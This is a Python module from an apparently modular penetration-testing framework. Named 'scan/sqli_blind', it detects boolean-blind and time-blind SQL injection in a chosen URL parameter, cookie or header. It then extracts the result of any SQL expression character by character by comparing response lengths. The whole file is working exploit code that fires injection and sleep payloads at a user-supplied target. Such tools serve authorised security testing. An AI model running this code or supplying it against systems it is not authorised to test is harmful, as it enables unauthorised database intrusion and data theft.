from core.payloads import BOOL_TRUE, BOOL_FALSE, TIME_PAYLOADS
from core.extractor import BlindExtractor
from core.utils import print_info, print_ok, print_warn
from modules.base import BaseModule

class Module(BaseModule):
    full_name = "scan/sqli_blind"
    description = "Boolean + time-blind SQLi with char-by-char extraction"
    kind = "scan"
    default_options = {
        "URL":       {"value": "", "required": True,  "desc": "Target URL"},
        "PARAM":     {"value": "", "required": True,  "desc": "Param to test"},
        "LOCATION":  {"value": "", "required": False, "desc": "GET|POST|COOKIE|HEADER"},
        "METHOD":    {"value": "GET", "required": False, "desc": "GET|POST"},
        "POST_DATA": {"value": "", "required": False, "desc": "POST body"},
        "COOKIE":    {"value": "", "required": False, "desc": "Cookie"},
        "MODE":      {"value": "both", "required": False, "desc": "bool|time|both"},
        "SLEEP":     {"value": "5", "required": False, "desc": "Time-blind sleep seconds"},
        "EXTRACT":   {"value": "", "required": False, "desc": "SQL expression to extract (needs bool)"},
        "EXTRACT_LEN": {"value": "20", "required": False, "desc": "Max chars to extract"},
    }

    def run(self):
        self.inj = self.make_injector()
        self.true_length = None
        self.false_length = None
        mode = self._get("MODE", "both").lower()
        sleep_s = float(self._get("SLEEP", "5"))

        if mode in ("bool", "both"):
            self._bool_detect()
        if mode in ("time", "both"):
            self._time_detect(sleep_s)

        extract = self._get("EXTRACT", "").strip()
        if extract and self.true_length is not None:
            max_len = int(self._get("EXTRACT_LEN", "20"))
            print_info(f"Blind-extracting: {extract} (max {max_len} chars)")
            self._extract(extract, max_len)

    def _bool_detect(self):
        print_info("[*] Boolean-blind test...")
        tr = self.inj.fire(self.client, BOOL_TRUE)
        fa = self.inj.fire(self.client, BOOL_FALSE)
        print_info(f"  true len={tr['length']}, false len={fa['length']}")
        if tr["length"] != fa["length"] and tr["length"] > 0 and fa["length"] > 0:
            self.true_length = tr["length"]
            self.false_length = fa["length"]
            print_warn("[!] BOOLEAN-BLIND detected")
            self.session_manager.add_finding(
                self.full_name, self.inj.url, self.inj.param,
                BOOL_TRUE, f"len diff={tr['length'] - fa['length']}", "boolean"
            )
        else:
            print_info("  no boolean blind signal")

    def _time_detect(self, sleep_s):
        print_info(f"[*] Time-blind test (SLEEP={sleep_s}s)...")
        import time
        t1_before = time.time()
        self.client.get(self.inj.url) if self.inj.location == "GET" else None
        b1 = self.inj.fire(self.client, "1")
        base_time = b1["time"]
        print_info(f"  baseline time={base_time:.2f}s")
        for db, tmpl in TIME_PAYLOADS.items():
            payload = tmpl.format(t=sleep_s)
            try:
                resp = self.inj.fire(self.client, payload)
                delta = resp["time"] - base_time
                print_info(f"  {db}: time={resp['time']:.2f}s delta={delta:.2f}s")
                if delta >= sleep_s * 0.7:
                    print_warn(f"[!] TIME-BLIND confirmed — {db}")
                    self.session_manager.add_finding(
                        self.full_name, self.inj.url, self.inj.param,
                        payload, f"sleep delta={delta:.2f}s", db
                    )
                    return
            except Exception as e:
                print_info(f"  {db}: error {e}")

    def _test_condition(self, expr):
        payload = self.inj.wrap(f" AND ({expr})")
        resp = self.inj.fire(self.client, payload)
        if self.true_length is None: return False
        diff_t = abs(resp["length"] - self.true_length)
        diff_f = abs(resp["length"] - self.false_length) if self.false_length else 9999
        return diff_t < diff_f

    def _extract(self, expr, max_len):
        ext = BlindExtractor(self._test_condition, max_len)
        result = ext.extract_string(expr, max_len)
        if result:
            print_ok(f"Extracted: {result}")
            self.session_manager.add_finding(
                self.full_name, self.inj.url, self.inj.param,
                expr, f"extracted={result}", "boolean-blind"
            )
        else:
            print_warn("Extraction returned empty")
